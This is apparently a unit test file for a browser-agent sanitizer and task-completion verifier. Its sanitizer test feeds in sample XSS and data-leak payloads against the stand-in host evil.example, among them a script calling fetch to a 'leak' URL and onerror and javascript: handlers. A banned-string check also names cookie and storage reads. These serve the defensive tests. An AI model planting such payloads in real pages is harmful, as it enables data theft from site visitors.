"""Fast unit & clean-room tests for src/web_ghost.py (WebGhost sanitizer + ConstraintVerifier + opt-in wiring)."""

from __future__ import annotations

import pathlib
import re
import sys
from typing import Any

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

import live_reflex
import web_ghost as wg


class _FakeBrowser:
    def __init__(self, dom: dict[str, Any]) -> None:
        self._dom = dom

    def sense_dom(self) -> dict[str, Any]:
        return self._dom


def test_clean_room_and_no_hidden_state_reads() -> None:
    src = (ROOT / "src" / "web_ghost.py").read_text(encoding="utf-8")
    banned = (
        "cuewright", "labelcrest", "nightbell", "skyfold", "rushvale", "campfinch",
        "wrenfield", "hushgate", "tickmoor", "pingus", "quadrapassel", "nibbles",
        "frozen_bubble", "frozen-bubble", "aim_trainer", "click_grid", "neon_breakout",
        "realtime-bench", "realtimeagents",
    )
    for b in banned:
        assert not re.search(b, src, re.I), f"banned string found: {b}"
    for forbidden_state in ("localStorage", "sessionStorage", "document.cookie"):
        assert forbidden_state not in src, f"hidden browser state access found: {forbidden_state}"
    print("PASS clean_room_and_no_hidden_state_reads")


def test_sanitizer_defense_in_depth() -> None:
    css = (
        '@import "https://evil.example/a.css"; '
        'body { background: url("https://evil.example/px.png"); '
        'mask: image-set(url("http://evil.example/b.png") 1x); '
        'cursor: url("data:image/png;base64,AAAA"), auto; }'
    )
    clean_css = wg.sanitize_css_for_ghost(css)
    assert "evil.example" not in clean_css
    assert "data:image/png;base64,AAAA" in clean_css

    html = (
        '<script>fetch("http://evil.example/leak")</script>'
        '<iframe src="http://evil.example/frame"></iframe>'
        '<img src="http://evil.example/i.png" onerror="alert(1)">'
        '<a href="javascript:alert(1)" onclick="steal()">Go</a>'
        '<div id="ok">Visible</div>'
    )
    clean_html = wg.sanitize_html_for_ghost(html, css_text=css)
    assert "evil.example" not in clean_html
    assert "<script" not in clean_html.lower()
    assert "<iframe" not in clean_html.lower()
    assert "onerror=" not in clean_html.lower()
    assert "onclick=" not in clean_html.lower()
    assert "default-src 'none'" in clean_html
    assert "Visible" in clean_html
    print("PASS sanitizer_defense_in_depth")


def test_constraint_verifier_traps_and_calibration() -> None:
    # Trap 1: adjacent benign + real warning ("0 errors, 2 warnings" must NOT be suppressed)
    b_trap1 = _FakeBrowser({
        "url": "http://127.0.0.1/app",
        "title": "Dashboard",
        "alerts": ["0 errors, 2 warnings remaining"],
        "elements": [],
        "text": "Status: 0 errors, 2 warnings remaining",
    })
    r1 = wg.verify_before_finish(b_trap1, "Resolve all warnings", run_xray=False)
    assert not r1.allow_finish and r1.confidence_tier == wg.TIER_NOT_VERIFIED

    # Trap 2: unsaved changes + partial ratio
    b_trap2 = _FakeBrowser({
        "url": "http://127.0.0.1/app",
        "title": "Form",
        "alerts": [],
        "elements": [{"uid": "e1", "tag": "button", "role": "button", "name": "Save", "text": "Save"}],
        "text": "Progress: 2/5 completed\nUnsaved changes",
    })
    r2 = wg.verify_before_finish(b_trap2, "Complete all items and save", run_xray=False)
    assert not r2.allow_finish and r2.confidence_tier == wg.TIER_NOT_VERIFIED

    # Clean pass with explicit requirement satisfied -> "I've got this"
    b_clean = _FakeBrowser({
        "url": "http://127.0.0.1/app",
        "title": "Settings",
        "alerts": [],
        "elements": [
            {"uid": "e1", "tag": "input", "role": "textbox", "name": "Limit", "text": "", "value": "250"},
        ],
        "text": "Limit: 250\nStatus: Saved\n0 errors",
    })
    r3 = wg.verify_before_finish(b_clean, 'Set "Limit" to "250"', run_xray=False)
    assert r3.allow_finish and r3.confidence_tier == wg.TIER_GOT_THIS

    # Unstructured task with no blockers -> "Watch with me"
    b_soft = _FakeBrowser({
        "url": "http://127.0.0.1/app",
        "title": "Home",
        "alerts": [],
        "elements": [],
        "text": "All items up to date.",
    })
    r4 = wg.verify_before_finish(b_soft, "Tidy up the workspace", run_xray=False)
    assert r4.allow_finish and r4.confidence_tier == wg.TIER_WATCH_ME
    print("PASS constraint_verifier_traps_and_calibration")


def test_opt_in_defaults_preserve_baseline() -> None:
    assert hasattr(live_reflex.ReflexAPI, "ghost_dry_run")
    assert hasattr(live_reflex.ReflexAPI, "verify_before_finish")
    import inspect
    sig = inspect.signature(live_reflex.LiveAgent.__init__)
    assert sig.parameters["verify_finish"].default is False
    assert sig.parameters["log_web_calibration"].default is False
    print("PASS opt_in_defaults_preserve_baseline")


if __name__ == "__main__":
    test_clean_room_and_no_hidden_state_reads()
    test_sanitizer_defense_in_depth()
    test_constraint_verifier_traps_and_calibration()
    test_opt_in_defaults_preserve_baseline()
    print("ALL WEB_GHOST TESTS PASSED")
